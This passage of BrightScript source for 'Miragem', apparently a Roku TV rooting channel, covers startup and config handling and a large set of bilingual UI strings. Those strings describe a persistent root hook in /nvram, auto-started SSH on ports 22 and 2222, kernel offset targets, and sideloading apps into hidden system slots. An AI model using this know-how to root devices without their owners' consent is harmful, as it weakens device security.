' =====================================================================
' Miragem - canal Roku (SceneGraph)
' Inicio/status, Sistema/Diagnostico/Logs, Controle (ECP via /api/remote),
' Loja de apps (GitHub + manager) e Ajustes.
' =====================================================================

sub init()
    m.defaultManager = "http://127.0.0.1:8090"
    m.defaultStore = "https://raw.githubusercontent.com/teogabrielofc/miragem-apps/main/index.json"
    m.defaultLang = "auto"
    m.defaultLaunchId = "dev"
    m.appVersion = "1.2.11"
    m.debugForceInstaller = false
    m.debugSkipGhostlock = false
    m.debugForceKernelUnsupported = false
    m.debugForceDiscovery = false
    m.autoApplyRoot = false
    m.autoRootStarted = false
    m.autoRootWaitEcp = false
    m.reapplyTried = false
    m.reapplyPending = false
    m.rpSeq = 0
    m.rpTaskBusy = false
    m.rpTaskReqId = ""
    m.rpTaskTag = ""
    m.rpTaskAction = ""
    m.rpTaskStartedAt = 0
    m.rpTaskTimeout = 60

    m.nav = ["home", "system", "control", "store", "settings"]
    m.navIndex = 0
    m.view = "home"
    m.mode = "manager"
    m.rootPollTicks = 0
    m.zone = "nav"
    m.rows = []
    m.visibleRows = []
    m.sel = 0
    m.scroll = 0
    m.maxRowsHome = 5
    m.maxRows = 7

    m.manager = m.defaultManager
    m.storeUrl = m.defaultStore
    m.langMode = "auto"
    m.lang = "pt"
    m.locale = ""
    m.launchId = m.defaultLaunchId
    loadConfig()
    resolveLang()

    m.statusData = invalid
    m.statusOnline = false
    m.statusLoaded = false
    m.sysinfo = invalid
    m.sysLoaded = false
    m.diag = invalid
    m.diagLoaded = false
    m.diagError = ""
    m.logs = invalid
    m.logsLoaded = false
    m.logsError = ""
    m.storeData = invalid
    m.storeOnline = false
    m.storeLoaded = false
    m.storeError = ""
    m.storeBase = dirOf(m.storeUrl)
    m.storeCatalog = []
    m.catalogSeen = {}
    m.storeMeta = invalid
    m.storeRepos = []
    m.repoFetched = {}
    m.catalogLoading = false
    m.catalogStarted = false
    m.primaryStoreDone = false
    m.localStoreData = invalid
    m.localStoreReady = false
    m.storeFallback = false
    m.storeMode = "list"
    m.slotApp = invalid
    m.storeBusy = false
    m.storeOp = ""
    m.storeOpId = ""
    m.storeOpName = ""
    m.storeOpMsg = ""
    m.storeOpPkgErr = ""
    m.storeFeedback = ""
    m.installed = {}
    m.appSlots = []
    m.appsLoaded = false
    m.appsLoading = false
    m.slotsLoaded = false
    m.slotsLoading = false
    m.appHelper = true
    m.appMsg = ""
    m.appError = ""
    m.rpStatus = invalid
    m.rpLoaded = false
    m.rpLoading = false
    m.rpBusy = false
    m.rpError = ""
    m.pvStatus = invalid
    m.pvLoaded = false
    m.pvLoading = false
    m.pvBusy = false
    m.pvError = ""
    m.modalOpen = false
    m.modalAction = ""
    m.modalData = invalid
    m.kbDialog = invalid
    m.kbTarget = ""
    m.reqSeq = 0
    m.reqQueue = []
    m.reqPending = false
    m.curReq = invalid
    m.pumpTicks = 0
    m.reqStartedAt = 0
    m.toastTicks = 0

    setupStrings()

    m.root = m.top.findNode("root")
    res = m.top.currentDesignResolution
    print "MIRAGEM: design resolution = "; res
    if res <> invalid and res.width > 0 and res.height > 0 then
        sx = res.width / 1920.0
        sy = res.height / 1080.0
        s = sx
        if sy < s then s = sy
        m.root.scale = [s, s]
        m.root.scaleRotateCenter = [0, 0]
        if res.width <= 1280 then
            m.top.findNode("bg").uri = "pkg:/images/bg_hd.png"
        end if
    end if

    vt = m.top.findNode("viewTitle")
    vt.scale = [1.32, 1.32]
    vt.scaleRotateCenter = [0, 0]
    mt = m.top.findNode("modalTitle")
    mt.scale = [1.18, 1.18]
    mt.scaleRotateCenter = [0, 0]

    m.task = m.top.findNode("task")
    m.task.observeField("payload", "onTaskPayload")
    m.rpTask = m.top.findNode("rpTask")
    m.rpTask.observeField("payload", "onRpTaskPayload")

    m.clockTimer = CreateObject("roSGNode", "Timer")
    m.clockTimer.duration = 20
    m.clockTimer.repeat = true
    m.clockTimer.observeField("fire", "onClockTick")
    m.clockTimer.control = "start"
    m.top.appendChild(m.clockTimer)

    m.pollTimer = CreateObject("roSGNode", "Timer")
    m.pollTimer.duration = 0.4
    m.pollTimer.repeat = true
    m.pollTimer.observeField("fire", "onPollTick")
    m.pollTimer.control = "start"
    m.top.appendChild(m.pollTimer)

    m.tvIp = getTvIp()
    print "MIRAGEM: init manager="; m.manager; " store="; m.storeUrl; " lang="; m.lang; " mode="; m.langMode; " locale="; m.locale

    m.bsTargets = loadTargetsFile("pkg:/targets.json")
    if targetCount(m.bsTargets) = 0 then m.bsTargets = loadTargetsFile("pkg:/bin/targets.json")
    m.kernelTargets = loadTargetsFile("pkg:/bin/kernels.json")
    if targetCount(m.kernelTargets) = 0 then m.kernelTargets = loadTargetsFile("pkg:/kernels.json")
    m.installer = newInstallerState()
    m.rootCheckPending = false
    m.ecpPending = false
    print "MIRAGEM: bsTargets="; targetCount(m.bsTargets); " ids="; targetIds(m.bsTargets); " kernelTargets="; targetCount(m.kernelTargets); " ids="; targetIds(m.kernelTargets)

    if m.debugForceInstaller then
        m.installer.stage = "menu"
        enterInstallerMode()
    else
        m.installer.stage = "checking"
        enterInstallerMode()
        ' rootcheck e iniciado no primeiro tick do Timer (depois do screen.Show)
    end if
    m.top.setFocus(true)
end sub

' ---------------------------------------------------------------- config

sub loadConfig()
    cfg = {}
    raw = ReadAsciiFile("pkg:/config.json")
    if raw <> invalid and raw <> "" then
        j = parseJson(raw)
        if j <> invalid then cfg = j
    end if
    if getStr(cfg, "manager") <> "" then m.manager = getStr(cfg, "manager")
    if getStr(cfg, "store") <> "" then m.storeUrl = getStr(cfg, "store")
    if getStr(cfg, "lang") <> "" then m.langMode = LCase(getStr(cfg, "lang"))
    if getStr(cfg, "launchId") <> "" then m.launchId = getStr(cfg, "launchId")
    if jsonFlag(cfg, "debugForceInstaller") then m.debugForceInstaller = true
    if jsonFlag(cfg, "debugSkipGhostlock") then m.debugSkipGhostlock = true
    if jsonFlag(cfg, "debugForceKernelUnsupported") then m.debugForceKernelUnsupported = true
    if jsonFlag(cfg, "debugForceDiscovery") then m.debugForceDiscovery = true
    if jsonFlag(cfg, "autoApplyRoot") then m.autoApplyRoot = true

    sec = CreateObject("roRegistrySection", "Miragem")
    oldStoreDemo = false
    if sec <> invalid then
        v = sec.Read("manager")
        if v <> invalid and v <> "" then m.manager = v
        v = sec.Read("store")
        if v <> invalid and v <> "" then
            if LCase(trimSlash(v)) = "http://192.168.18.150:8800" then
                ' default antigo de demo (IP local): migra para o catalogo do GitHub
                oldStoreDemo = true
            else
                m.storeUrl = v
            end if
        end if
        ' Override manual novo (langMode); o antigo "lang" automatico das versoes
        ' anteriores e ignorado para o default continuar sendo auto.
        v = sec.Read("langMode")
        if v <> invalid and v <> "" then m.langMode = LCase(v)
        v = sec.Read("launchId")
        if v <> invalid and v <> "" then m.launchId = v
    end if
    m.manager = trimSlash(m.manager)
    m.storeUrl = trimSlash(m.storeUrl)
    if m.langMode <> "auto" and m.langMode <> "pt" and m.langMode <> "en" then m.langMode = "auto"
    if oldStoreDemo and sec <> invalid then
        sec.Write("store", m.storeUrl)
        sec.Flush()
    end if
end sub

sub saveConfig()
    sec = CreateObject("roRegistrySection", "Miragem")
    if sec <> invalid then
        sec.Write("manager", m.manager)
        sec.Write("store", m.storeUrl)
        sec.Write("langMode", m.langMode)
        sec.Write("launchId", m.launchId)
        sec.Flush()
    end if
end sub

function detectLocale() as String
    loc = ""
    di = CreateObject("roDeviceInfo")
    if di <> invalid then
        v = di.GetCurrentLocale()
        if type(v) = "String" then loc = v
    end if
    return loc
end function

sub resolveLang()
    if m.langMode = "pt" then
        m.lang = "pt"
        return
    end if
    if m.langMode = "en" then
        m.lang = "en"
        return
    end if
    loc = detectLocale()
    m.locale = loc
    low = LCase(loc)
    if Left(low, 2) = "pt" then
        m.lang = "pt"
    else
        m.lang = "en"
    end if
    print "MIRAGEM: lang auto locale='"; loc; "' -> "; m.lang
end sub

' ---------------------------------------------------------------- strings

sub setupStrings()
    m.str = {
        pt: {
            nav_home: "Início", nav_system: "Sistema",
            nav_control: "Controle", nav_store: "Loja", nav_settings: "Ajustes",
            eyebrow: "MIRAGEM · CANAL ROKU",
            home_title: "Sua TV, outras possibilidades.",
            home_sub: "Root, diagnóstico, controle e loja de apps em um só app.",
            system_title: "Sistema",
            system_sub: "Informações da TV, diagnóstico e logs do gerenciador.",
            logs_title: "Logs",
            logs_sub: "Últimas linhas dos logs disponíveis no gerenciador.",
            control_title: "Controle",
            control_sub: "Envie teclas ECP e comandos pela API do gerenciador.",
            store_title: "Loja",
            store_sub: "Apps do repositório Miragem Apps no GitHub: instale ou remova pelo gerenciador da TV.",
            settings_title: "Ajustes",
            settings_sub: "Endereços do manager e da loja, idioma e app padrão.",
            on: "Ativo", off: "Desligado", offline: "Offline", online: "Online",
            loading: "Carregando…",
            tile_root: "ROOT", tile_superroot: "SUPERROOT", tile_shell: "SHELL 2222 · DEV", tile_store: "LOJA",
            refresh: "Atualizar", open: "Abrir", install: "Instalar", remove: "Remover",
            view: "Ver", send: "Enviar", edit: "Editar", test: "Testar", reset: "Restaurar",
            retry: "Tentar", details: "Detalhes", use: "Usar",
            home_refresh: "Atualizar status",
            home_system: "Sistema e diagnóstico",
            home_control: "Controle remoto", home_store: "Loja de apps",
            manager_online: "Manager online",
            manager_offline: "Manager offline",
            manager_offline_sub: "Sem resposta do manager. A loja do GitHub ainda pode ser consultada; instalar/remover apps exige o manager.",
            logging: "Carregando…",
            store_refresh: "Atualizar catálogo e apps",
            store_offline: "Loja offline ou inacessível",
            store_manager_required: "Manager offline: não dá para instalar ou remover apps agora.",
            store_no_apps: "Nenhum app disponível no catálogo.",
            store_installed_tag: "INSTALADO",
            store_available_tag: "DISPONÍVEL",
            store_status_installed: "Instalado",
            store_status_available: "Disponível",
            store_warning: "Aviso",
            store_target_hint: "Slot / alvo",
            store_label_id: "ID",
            store_label_version: "Versão",
            store_label_kind: "Tipo",
            store_label_author: "Autor",
            store_label_entry: "Entry",
            store_label_target: "Target",
            store_label_package: "Pacote",
            store_label_size: "Tamanho",
            store_label_md5: "MD5",
            store_label_repo: "Repositório",
            store_label_status: "Status",
            store_label_requires_root: "Requer root",
            store_label_slot: "Slot",
            store_yes: "Sim", store_no: "Não",
            store_detail_hint_install: "OK: escolher slot e instalar · Back: fechar",
            store_detail_hint_remove: "OK: remover app · Back: fechar",
            store_fail_title: "Falha na loja",
            store_ok_title: "Loja",
            store_feedback_installed: "Instalado:",
            store_feedback_removed: "Removido:",
            store_feedback_fail: "Falhou:",
            store_already: "já estava instalado",
            store_pkg_both_failed: "Pacote: {pkg} · Instalação: {local}",
            store_msg_download: "Baixando pacote de",
            store_msg_uploading: "Enviando pacote de",
            store_msg_installing: "Instalando",
            store_msg_removing: "Removendo",
            store_msg_fallback: "Fallback: instalando sem reenviar pacote:",
            store_slot_title: "Escolher slot",
            store_slot_sub: "Automático (recomendado) ou slot oculto seguro (tema/protetor de tela); apps visíveis da Home não são oferecidos; Back cancela.",
            store_slot_auto: "Automático (slot oculto seguro)",
            store_slot_auto_desc: "apps.sh escolhe um slot oculto seguro e mantém o ID original para instalar e aparecer na Home/ECP; remova para restaurar.",
            store_slot_empty: "Nenhum slot oculto seguro livre; use Automático ou atualize.",
            store_slot_note: "Slots ocultos seguros",
            store_slot_note_sub: "Instalar usa o mesmo ID do slot (substitui o tema/protetor enquanto instalado); Abrir na Home ou pela linha Abrir app; Remover restaura o original.",
            store_launch: "Abrir app",
            store_launch_sub: "ECP /launch/",
            store_slot_loading: "Carregando slots…",
            store_slot_kind_theme: "tema",
            store_slot_kind_screensaver: "protetor de tela",
            store_slot_kind_app: "app",
            store_slot_kind_ndk: "ndk",
            store_slot_kind_other: "slot",
            store_slot_recommended: "recomendado",
            store_slot_safe: "seguro",
            store_slot_hidden: "oculto",
            store_slot_protected: "protegido",
            store_slot_used_by: "em uso:",
            sys_refresh: "Atualizar sistema e diagnóstico",
            sys_logs: "Abrir logs (miragemd · home-lite · dmesg)",
            sys_summary: "Resumo do diagnóstico",
            sys_info_sys: "Sistema",
            sys_info_mem: "Memória e disco",
            sys_info_root: "Root e Superroot",
            sys_info_net: "Rede e DNS",
            logs_refresh: "Atualizar logs",
            log_view: "Ver",
            ctrl_home: "Home", ctrl_back: "Voltar", ctrl_up: "Cima", ctrl_down: "Baixo",
            ctrl_left: "Esquerda", ctrl_right: "Direita", ctrl_ok: "OK",
            ctrl_play: "Play/Pause", ctrl_power: "Power", ctrl_volup: "Volume +",
            ctrl_voldown: "Volume −", ctrl_mute: "Mudo", ctrl_info: "Info",
            ctrl_replay: "Replay", ctrl_fwd: "Avançar", ctrl_rev: "Retroceder",
            ctrl_reload: "Recarregar Home",
            ctrl_query: "Consultar app ativo (active-app)",
            ctrl_launch: "Abrir app por ID",
            ctrl_setid: "Definir ID do app…",
            set_manager: "Manager (TV)", set_store: "Loja de apps (index.json)",
            set_lang: "Idioma / Language", set_launchid: "ID do app para abrir",
            set_test: "Testar conexões", set_reset: "Restaurar endereços padrão",
            set_info: "Configuração",
            set_reapply: "Reaplicar apps do registro",
            set_reapply_do: "Reaplicar",
            reapply_running: "Reaplicando apps do registro…",
            reapply_fail: "Falha ao reaplicar apps",
            lang_auto: "Automático",
            lang_detected: "detectado",
            lang_pt: "Português (PT)",
            lang_en: "English (EN)",
            kb_hint: "Digite o valor e escolha OK", kb_ok: "OK", kb_cancel: "Cancelar",
            modal_hint: "OK ou Back para fechar",
            ctrl_fail: "Falha no controle", ctrl_query_title: "App ativo",
            toast_sent: "Comando enviado", toast_launch: "Abrindo app ",
            toast_refresh: "Atualizando…", toast_saved: "Configuração salva",
            toast_offline: "Manager offline", toast_reset: "Endereços padrão restaurados",
            toast_test: "Testando conexões…",
            hint_nav: "↑↓ menu · → ou OK entrar · Replay atualizar · Back voltar/sair",
            hint_content: "↑↓ rolar · OK selecionar · ← menu · Back voltar · Replay atualizar",
            hint_modal: "OK ou Back para fechar",
            nav_foot: "miragem 1.2.0" + Chr(10) + "SceneGraph · Roku OS" + Chr(10) + "manager:" + Chr(10),
            no_internet: "sem conexão",
            experimental: "EXPERIMENTAL",
            set_rp: "Root persistente pós-boot (V2)",
            rp_refresh: "Atualizar diagnóstico da persistência",
            rp_state_enabled: "Ativado", rp_state_disabled: "Desativado",
            rp_state_not_installed: "Não instalado", rp_state_partial: "Parcial",
            rp_state_foreign: "Hook externo",
            rp_cap_validated: "Mecanismo presente · alvo validado legacy (H536X 15.0.4.5537 v1; 15.3.4.2402 v2 experimental)",
            rp_cap_experimental: "Mecanismo presente · alvo derivado experimental",
            rp_cap_needs_port: "Mecanismo presente · sem payload/offsets para este kernel/build",
            rp_cap_unsupported: "Mecanismo ausente nesta TV/build",
            rp_btn_enable: "Ativar", rp_btn_disable: "Desativar",
            rp_pending: "Diagnóstico não carregado",
            rp_loading: "Consultando persistência…",
            rp_error: "Falha no diagnóstico",
            rp_busy: "Operação em andamento…",
            rp_offline: "Manager offline: não dá para consultar/ativar a persistência agora.",
            rp_toast_enabled: "Root persistente ativado para o próximo boot (sem reboot).",
            rp_toast_disabled: "Root persistente desativado; hook removido/restaurado.",
            rp_fail_title: "Root persistente",
            rp_confirm_enable_title: "Ativar root persistente (V2)?",
            rp_confirm_enable_body: "Instala um hook reversível em /nvram/SharedObjectNumPages (lido no boot pelo init script S20nvram_sharedobject ou equivalente detectado). No próximo boot, root/superroot/manager/SSH 22/2222 sobem automaticamente (SSH automático). Nada é reiniciado agora; Desativar remove o hook/restaura o backup. Requer H536X 15.0.4.5537 validado ou alvo derivado experimental com target.env coerente.",
            rp_confirm_experimental_warn: "AVISO EXPERIMENTAL: kernel/build não validado. Offset errado pode causar freeze/bootloop; limite de 3 tentativas persistente. Só ative com root inicial e aceitando o risco.",
            rp_confirm_disable_title: "Desativar root persistente?",
            rp_confirm_disable_body: "Remove o hook /nvram/SharedObjectNumPages (ou restaura o backup .pre) e remove ENABLED. O root atual continua até o próximo reboot; não há reboot automático.",
            rp_unsupported_title: "Persistência indisponível",
            rp_unsupported_body: "O hook de boot não está disponível nesta TV/build ou não há payload/offsets coerentes para este kernel/build. Derive o port no Studio/autoport (needs_port) ou use uma build compatível.",
            rp_foreign_title: "Hook externo detectado",
            rp_foreign_body: "O arquivo do hook tem conteúdo diferente do Miragem; não foi alterado. Verifique /nvram/SharedObjectNumPages manualmente.",
            rp_attempts_short: "tentativas",
            rp_reboot_note: "Sem reboot automático.",
            set_privacy: "Miragem Privacy (ELF nativo)",
            pv_refresh: "Atualizar status do Privacy",
            pv_loading: "Consultando Privacy…",
            pv_pending: "Status do Privacy não carregado",
            pv_busy: "Operação do Privacy em andamento…",
            pv_offline: "Manager offline: não dá para consultar/alterar o Privacy agora.",
            pv_error: "Falha no Privacy",
            pv_active: "Ativo", pv_limited: "limitado", pv_disabled: "Desligado",
            pv_inactive: "Inativo", pv_partial: "Parcial", pv_legacy: "modo legado",
            pv_not_configured: "Não habilitado no boot",
            pv_btn_enable: "Ativar proteção",
            pv_btn_disable: "Desativar e restaurar",
            pv_toast_enabled: "Privacy ativado e salvo em autostart.conf.",
            pv_toast_disabled: "Privacy desativado e estado original restaurado.",
            pv_fail_title: "Miragem Privacy",
            pv_confirm_enable_title: "Ativar Miragem Privacy?",
            pv_confirm_enable_body: "Grava a linha allowlist em /nvram/miragem/autostart.conf e executa o ELF nativo agora. No próximo boot, o Privacy é aplicado automaticamente após root+superroot. Em Roku OS 15.3.4 o firewall IPv4 fica em modo sinkhole (limitado, sem IPv6).",
            pv_confirm_disable_title: "Desativar e restaurar Privacy?",
            pv_confirm_disable_body: "Remove a linha de /nvram/miragem/autostart.conf, executa o ELF restore (remove firewall/hosts/DNS da sessão e restaura o LinkDB real+overlay pelo backup) e não reaplica no próximo boot.",
            pv_requires_root: "Requer root+superroot ativos para aplicar o Privacy.",
            pv_unsupported_title: "Privacy indisponível",
            pv_unsupported_body: "O ELF miragem-privacy ainda não está instalado em /nvram/miragem/bin. Reaplique/atualize o root persistente ou abra o root para fazer o staging; depois tente de novo.",
            pv_hint: "OK confirma · Back cancela"
        },
        en: {
            nav_home: "Home", nav_system: "System",
            nav_control: "Control", nav_store: "Store", nav_settings: "Settings",
            eyebrow: "MIRAGEM · ROKU CHANNEL",
            home_title: "Your TV, other possibilities.",
            home_sub: "Root, diagnostics, remote control and app store in one app.",
            system_title: "System",
            system_sub: "TV information, diagnostics and manager logs.",
            logs_title: "Logs",
            logs_sub: "Latest lines from logs available on the manager.",
            control_title: "Control",
            control_sub: "Send ECP keys and commands through the manager API.",
            store_title: "Store",
            store_sub: "Apps from the Miragem Apps repository on GitHub: install or remove through the TV manager.",
            settings_title: "Settings",
            settings_sub: "Manager and store addresses, language and default app.",
            on: "Active", off: "Off", offline: "Offline", online: "Online",
            loading: "Loading…",
            tile_root: "ROOT", tile_superroot: "SUPERROOT", tile_shell: "SHELL 2222 · DEV", tile_store: "STORE",
            refresh: "Refresh", open: "Open", install: "Install", remove: "Remove",
            view: "View", send: "Send", edit: "Edit", test: "Test", reset: "Reset",
            retry: "Retry", details: "Details", use: "Use",
            home_refresh: "Refresh status",
            home_system: "System & diagnostics",
            home_control: "Remote control", home_store: "App store",
            manager_online: "Manager online",
            manager_offline: "Manager offline",
            manager_offline_sub: "No response from manager. The GitHub store can still be browsed; installing/removing apps requires the manager.",
            logging: "Loading…",
            store_refresh: "Refresh catalog and apps",
            store_offline: "Store offline or unreachable",
            store_manager_required: "Manager offline: cannot install or remove apps right now.",
            store_no_apps: "No apps available in the catalog.",
            store_installed_tag: "INSTALLED",
            store_available_tag: "AVAILABLE",
            store_status_installed: "Installed",
            store_status_available: "Available",
            store_warning: "Warning",
            store_target_hint: "Slot / target",
            store_label_id: "ID",
            store_label_version: "Version",
            store_label_kind: "Kind",
            store_label_author: "Author",
            store_label_entry: "Entry",
            store_label_target: "Target",
            store_label_package: "Package",
            store_label_size: "Size",
            store_label_md5: "MD5",
            store_label_repo: "Repository",
            store_label_status: "Status",
            store_label_requires_root: "Requires root",
            store_label_slot: "Slot",
            store_yes: "Yes", store_no: "No",
            store_detail_hint_install: "OK: pick a slot and install · Back: close",
            store_detail_hint_remove: "OK: remove app · Back: close",
            store_fail_title: "Store failure",
            store_ok_title: "Store",
            store_feedback_installed: "Installed:",
            store_feedback_removed: "Removed:",
            store_feedback_fail: "Failed:",
            store_already: "already installed",
            store_pkg_both_failed: "Package: {pkg} · Install: {local}",
            store_msg_download: "Downloading package for",
            store_msg_uploading: "Uploading package for",
            store_msg_installing: "Installing",
            store_msg_removing: "Removing",
            store_msg_fallback: "Fallback: installing without re-uploading package:",
            store_slot_title: "Pick a slot",
            store_slot_sub: "Automatic (recommended) or a safe hidden slot (theme/screensaver); visible Home apps are not offered; Back cancels.",
            store_slot_auto: "Automatic (safe hidden slot)",
            store_slot_auto_desc: "apps.sh picks a safe hidden slot and keeps the original ID so it installs and appears on Home/ECP; remove to restore.",
            store_slot_empty: "No free safe hidden slot; use Automatic or refresh.",
            store_slot_note: "Safe hidden slots",
            store_slot_note_sub: "Install reuses the slot ID (replaces the theme/screensaver while installed); open from Home or the Launch app row; Remove restores the original.",
            store_launch: "Launch app",
            store_launch_sub: "ECP /launch/",
            store_slot_loading: "Loading slots…",
            store_slot_kind_theme: "theme",
            store_slot_kind_screensaver: "screensaver",
            store_slot_kind_app: "app",
            store_slot_kind_ndk: "ndk",
            store_slot_kind_other: "slot",
            store_slot_recommended: "recommended",
            store_slot_safe: "safe",
            store_slot_hidden: "hidden",
            store_slot_protected: "protected",
            store_slot_used_by: "used by:",
            sys_refresh: "Refresh system and diagnostics",
            sys_logs: "Open logs (miragemd · home-lite · dmesg)",
            sys_summary: "Diagnostics summary",
            sys_info_sys: "System",
            sys_info_mem: "Memory and disk",
            sys_info_root: "Root and Superroot",
            sys_info_net: "Network and DNS",
            logs_refresh: "Refresh logs",
            log_view: "View",
            ctrl_home: "Home", ctrl_back: "Back", ctrl_up: "Up", ctrl_down: "Down",
            ctrl_left: "Left", ctrl_right: "Right", ctrl_ok: "OK",
            ctrl_play: "Play/Pause", ctrl_power: "Power", ctrl_volup: "Volume +",
            ctrl_voldown: "Volume −", ctrl_mute: "Mute", ctrl_info: "Info",
            ctrl_replay: "Replay", ctrl_fwd: "Fast Forward", ctrl_rev: "Rewind",
            ctrl_reload: "Reload Home",
            ctrl_query: "Query active app (active-app)",
            ctrl_launch: "Launch app by ID",
            ctrl_setid: "Set app ID…",
            set_manager: "Manager (TV)", set_store: "App store (index.json)",
            set_lang: "Idioma / Language", set_launchid: "App ID to launch",
            set_test: "Test connections", set_reset: "Restore default addresses",
            set_info: "Configuration",
            set_reapply: "Reapply registry apps",
            set_reapply_do: "Reapply",
            reapply_running: "Reapplying registry apps…",
            reapply_fail: "Failed to reapply apps",
            lang_auto: "Auto",
            lang_detected: "detected",
            lang_pt: "Português (PT)",
            lang_en: "English (EN)",
            kb_hint: "Type the value and choose OK", kb_ok: "OK", kb_cancel: "Cancel",
            modal_hint: "OK or Back to close",
            ctrl_fail: "Remote failed", ctrl_query_title: "Active app",
            toast_sent: "Command sent", toast_launch: "Launching app ",
            toast_refresh: "Refreshing…", toast_saved: "Settings saved",
            toast_offline: "Manager offline", toast_reset: "Default addresses restored",
            toast_test: "Testing connections…",
            hint_nav: "↑↓ menu · → or OK enter · Replay refresh · Back back/exit",
            hint_content: "↑↓ scroll · OK select · ← menu · Back back · Replay refresh",
            hint_modal: "OK or Back to close",
            nav_foot: "miragem 1.2.0" + Chr(10) + "SceneGraph · Roku OS" + Chr(10) + "manager:" + Chr(10),
            no_internet: "no connection",
            experimental: "EXPERIMENTAL",
            set_rp: "Persistent root after boot (V2)",
            rp_refresh: "Refresh persistence diagnostics",
            rp_state_enabled: "Enabled", rp_state_disabled: "Disabled",
            rp_state_not_installed: "Not installed", rp_state_partial: "Partial",
            rp_state_foreign: "Foreign hook",
            rp_cap_validated: "Mechanism present · validated legacy target (H536X 15.0.4.5537 v1; 15.3.4.2402 v2 experimental)",
            rp_cap_experimental: "Mechanism present · experimental derived target",
            rp_cap_needs_port: "Mechanism present · no payload/offsets for this kernel/build",
            rp_cap_unsupported: "Mechanism absent on this TV/build",
            rp_btn_enable: "Enable", rp_btn_disable: "Disable",
            rp_pending: "Diagnostics not loaded",
            rp_loading: "Checking persistence…",
            rp_error: "Diagnostics failed",
            rp_busy: "Operation in progress…",
            rp_offline: "Manager offline: cannot check/enable persistence right now.",
            rp_toast_enabled: "Persistent root enabled for next boot (no reboot).",
            rp_toast_disabled: "Persistent root disabled; hook removed/restored.",
            rp_fail_title: "Persistent root",
            rp_confirm_enable_title: "Enable persistent root (V2)?",
            rp_confirm_enable_body: "Installs a reversible hook at /nvram/SharedObjectNumPages (read at boot by S20nvram_sharedobject or equivalent detected init script). On next boot, root/superroot/manager/SSH 22/2222 start automatically (automatic SSH). Nothing reboots now; Disable removes the hook/restores backup. Requires validated H536X 15.0.4.5537 or experimental derived target with matching target.env.",
            rp_confirm_experimental_warn: "EXPERIMENTAL WARNING: unvalidated kernel/build. Wrong offsets can freeze/bootloop; persistent 3-attempt limit. Only enable with initial root and accepting the risk.",
            rp_confirm_disable_title: "Disable persistent root?",
            rp_confirm_disable_body: "Removes /nvram/SharedObjectNumPages hook (or restores .pre backup) and removes ENABLED. Current root stays until next reboot; no automatic reboot.",
            rp_unsupported_title: "Persistence unavailable",
            rp_unsupported_body: "Boot hook is unavailable on this TV/build or there is no coherent payload/offsets for this kernel/build. Derive the port in Studio/autoport (needs_port) or use a compatible build.",
            rp_foreign_title: "Foreign hook detected",
            rp_foreign_body: "Hook file content differs from Miragem; it was not changed. Check /nvram/SharedObjectNumPages manually.",
            rp_attempts_short: "attempts",
            rp_reboot_note: "No automatic reboot.",
            set_privacy: "Miragem Privacy (native ELF)",
            pv_refresh: "Refresh Privacy status",
            pv_loading: "Checking Privacy…",
            pv_pending: "Privacy status not loaded",
            pv_busy: "Privacy operation in progress…",
            pv_offline: "Manager offline: cannot check/change Privacy right now.",
            pv_error: "Privacy failed",
            pv_active: "Active", pv_limited: "limited", pv_disabled: "Off",
            pv_inactive: "Inactive", pv_partial: "Partial", pv_legacy: "legacy mode",
            pv_not_configured: "Not enabled at boot",
            pv_btn_enable: "Enable protection",
            pv_btn_disable: "Disable and restore",
            pv_toast_enabled: "Privacy enabled and saved to autostart.conf.",
            pv_toast_disabled: "Privacy disabled and original state restored.",
            pv_fail_title: "Miragem Privacy",
            pv_confirm_enable_title: "Enable Miragem Privacy?",
            pv_confirm_enable_body: "Writes the allowlist line to /nvram/miragem/autostart.conf and runs the native ELF now. On the next boot Privacy is applied automatically after root+superroot. On Roku OS 15.3.4 the IPv4 firewall runs in sinkhole mode (limited, no IPv6).",
            pv_confirm_disable_title: "Disable and restore Privacy?",
            pv_confirm_disable_body: "Removes the line from /nvram/miragem/autostart.conf, runs the ELF restore (removes session firewall/hosts/DNS and restores real+overlay LinkDB from backup) and does not reapply on next boot.",
            pv_requires_root: "Requires active root+superroot to apply Privacy.",
            pv_unsupported_title: "Privacy unavailable",
            pv_unsupported_body: "The miragem-privacy ELF is not installed in /nvram/miragem/bin yet. Re-stage/update root persistence or enter root to stage it, then try again.",
            pv_hint: "OK confirms · Back cancels"
        }
    }
end sub

function T(k as String) as String
    d = m.str[m.lang]
    if d <> invalid and d.DoesExist(k) then return d[k]
    d = m.str["pt"]
    if d <> invalid and d.DoesExist(k) then return d[k]
    return k
end function

function tr(k as String) as String
    return T(k)
end function

sub toggleLang()
    if m.langMode = "auto" then
        m.langMode = "pt"
    else if m.langMode = "pt" then
        m.langMode = "en"
    else
        m.langMode = "auto"
    end if
    resolveLang()
    saveConfig()
    showToast(T("toast_saved"))
end sub

' ---------------------------------------------------------------- helpers

function parseJson(txt as String) as Object
    if txt = invalid or txt = "" then return invalid
    return ParseJSON(txt)
end function

function getStr(o as Object, k as String) as String
    if o = invalid then return ""
    if type(o) <> "roAssociativeArray" then return ""
    if not o.DoesExist(k) then return ""
    v = o[k]
    if v = invalid then return ""
    return v
end function

function getInt(o as Object, k as String) as Integer
    if o = invalid or type(o) <> "roAssociativeArray" then return 0
    if not o.DoesExist(k) then return 0
    v = o[k]
    if v = invalid then return 0
    return Int(v)
end function

function truthy(v as Dynamic) as Boolean
    if v = true or v = 1 then return true
    if type(v) = "String" then
        s = LCase(v)
        if s = "true" or s = "1" then return true
    end if
    return false
end function

function jsonFlag(o as Object, k as String) as Boolean
    if o = invalid or type(o) <> "roAssociativeArray" then return false
    if not o.DoesExist(k) then return false
    return truthy(o[k])
end function

function trimSlash(u as String) as String
    s = u
    while Len(s) > 0 and Mid(s, Len(s), 1) = "/"
        s = Left(s, Len(s) - 1)
    end while
    return s
end function

function TrimStr(s as String) as String
    r = s
    while Len(r) > 0 and (Left(r, 1) = " " or Left(r, 1) = Chr(9) or Left(r, 1) = Chr(10) or Left(r, 1) = Chr(13))
        r = Mid(r, 2)
    end while
    while Len(r) > 0 and (Right(r, 1) = " " or Right(r, 1) = Chr(9) or Right(r, 1) = Chr(10) or Right(r, 1) = Chr(13))
        r = Left(r, Len(r) - 1)
    end while
    return r
end function

function hostOf(u as String) as String
    s = u
    p = Instr(1, s, "://")
    if p > 0 then s = Mid(s, p + 3)
    p = Instr(1, s, "/")
    if p > 0 then s = Left(s, p - 1)
    return s
end function

function dirOf(u as String) as String
    s = trimSlash(u)
    lastSlash = 0
    startIdx = 1
    while true
        p = Instr(startIdx, s, "/")
        if p = 0 then exit while
        lastSlash = p
        startIdx = p + 1
    end while
    if lastSlash <= 8 then return s
    return Mid(s, 1, lastSlash - 1)
end function

function startsHttp(u as String) as Boolean
    if u = invalid then return false
